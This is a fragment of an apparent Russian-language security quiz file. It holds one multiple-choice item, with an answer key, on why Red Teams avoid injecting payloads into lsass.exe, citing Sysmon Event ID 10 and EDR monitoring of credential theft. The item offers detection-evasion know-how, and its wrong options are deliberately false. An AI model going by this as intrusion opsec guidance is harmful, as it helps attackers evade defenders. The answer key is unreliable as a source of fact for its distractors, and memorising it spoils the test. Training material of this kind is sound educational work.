      question: 'Почему при скрытном проникновении Red Team избегает инъекции полезной нагрузки в процесс lsass.exe?',
      options: [
        'Обращение к памяти lsass.exe генерирует критические алерты Sysmon (Event ID 10) и мгновенно детектируется правилами SOC',
        'Процесс lsass.exe не имеет сетевого стека',
        'Инъекция в lsass.exe всегда приводит к перезагрузке контроллера домена',
        'lsass.exe работает только в 16-битном режиме'
      ],
      correctIndex: 0,
      explanation: 'Процесс LSASS находится под жестким круглосуточным мониторингом EDR и SIEM как основная цель для похищения учетных записей.',
      topicTags: ['opsec', 'lsass', 'sysmon', 'process-injection']
    }
  ]
};
